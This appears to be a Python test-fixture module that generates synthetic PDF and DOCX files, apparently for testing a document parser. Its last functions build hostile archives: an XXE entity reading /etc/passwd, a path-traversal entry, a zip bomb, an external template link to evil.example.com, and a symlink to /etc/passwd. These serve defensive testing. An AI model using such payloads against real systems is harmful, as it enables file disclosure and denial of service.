"""Synthetic test fixtures for PDF and DOCX document testing."""

from __future__ import annotations

import io
import zipfile

from pypdf import PdfWriter
from pypdf.generic import DecodedStreamObject, DictionaryObject, NameObject


def make_pdf(text: str = "Built SQL reports.", pages: int = 1) -> bytes:
    """Generate a valid synthetic PDF with single or multiple text blocks."""
    writer = PdfWriter()
    for _ in range(pages):
        page = writer.add_blank_page(width=200, height=200)
        font = DictionaryObject(
            {
                NameObject("/Type"): NameObject("/Font"),
                NameObject("/Subtype"): NameObject("/Type1"),
                NameObject("/BaseFont"): NameObject("/Helvetica"),
            }
        )
        page[NameObject("/Resources")] = DictionaryObject(
            {NameObject("/Font"): DictionaryObject({NameObject("/F1"): writer._add_object(font)})}
        )
        stream = DecodedStreamObject()
        # BT /F1 12 Tf 10 100 Td (text) Tj ET
        escaped_text = text.replace("(", "\\(").replace(")", "\\)")
        stream.set_data(f"BT /F1 12 Tf 10 100 Td ({escaped_text}) Tj ET".encode("latin-1"))
        page[NameObject("/Contents")] = writer._add_object(stream)
    buf = io.BytesIO()
    writer.write(buf)
    return buf.getvalue()


def make_encrypted_pdf(password: str = "password123") -> bytes:
    """Generate an encrypted PDF that cannot be read without credentials."""
    writer = PdfWriter()
    writer.add_blank_page(width=200, height=200)
    writer.encrypt(password)
    buf = io.BytesIO()
    writer.write(buf)
    return buf.getvalue()


def make_scan_pdf(pages: int = 1) -> bytes:
    """Generate a scan PDF containing no extractable text characters."""
    writer = PdfWriter()
    for _ in range(pages):
        writer.add_blank_page(width=200, height=200)
    buf = io.BytesIO()
    writer.write(buf)
    return buf.getvalue()


def make_docx(
    paragraphs: list[str] | None = None,
    table_rows: list[list[str]] | None = None,
) -> bytes:
    """Generate a valid DOCX document containing paragraphs and table cells."""
    if paragraphs is None:
        paragraphs = ["Synthetic paragraph one", "Synthetic paragraph two"]
    if table_rows is None:
        table_rows = [["Table cell one", "Table cell two"]]

    p_xml = "".join(f"<w:p><w:r><w:t>{p}</w:t></w:r></w:p>" for p in paragraphs)
    t_xml = ""
    if table_rows:
        rows_xml = ""
        for row in table_rows:
            cells_xml = "".join(
                f"<w:tc><w:p><w:r><w:t>{cell}</w:t></w:r></w:p></w:tc>" for cell in row
            )
            rows_xml += f"<w:tr>{cells_xml}</w:tr>"
        t_xml = f"<w:tbl>{rows_xml}</w:tbl>"

    doc_xml = f"""<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    {p_xml}
    {t_xml}
  </w:body>
</w:document>"""

    content_types = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>"""

    rels = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>"""

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", content_types)
        z.writestr("_rels/.rels", rels)
        z.writestr("word/document.xml", doc_xml)
    return buf.getvalue()


def make_dtd_archive() -> bytes:
    """Generate a malicious DOCX ZIP with DTD/entity declarations."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr(
            "word/document.xml",
            """<?xml version="1.0"?>
<!DOCTYPE document [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<document>&xxe;</document>""",
        )
    return buf.getvalue()


def make_traversal_archive() -> bytes:
    """Generate a zip archive with path traversal entry."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("../../etc/passwd", "root:x:0:0")
        z.writestr("word/document.xml", "<document/>")
    return buf.getvalue()


def make_zip_bomb() -> bytes:
    """Generate a zip archive exceeding safe compression ratios."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        # 10 MiB of zero bytes compresses to ~10 KiB (>100:1 ratio)
        z.writestr("word/document.xml", b"\x00" * (10 * 1024 * 1024))
    return buf.getvalue()


def make_external_rels_archive() -> bytes:
    """Generate a DOCX zip archive with external relationship."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr(
            "word/_rels/document.xml.rels",
            """<?xml version="1.0"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example.com/template.dotm" TargetMode="External"/>
</Relationships>""",
        )
        z.writestr("word/document.xml", "<document/>")
    return buf.getvalue()


def make_symlink_archive() -> bytes:
    """Generate a zip archive containing a symlink entry."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        info = zipfile.ZipInfo("word/document.xml")
        info.create_system = 3  # Unix
        info.external_attr = 0o120777 << 16  # S_IFLNK
        z.writestr(info, "/etc/passwd")
    return buf.getvalue()
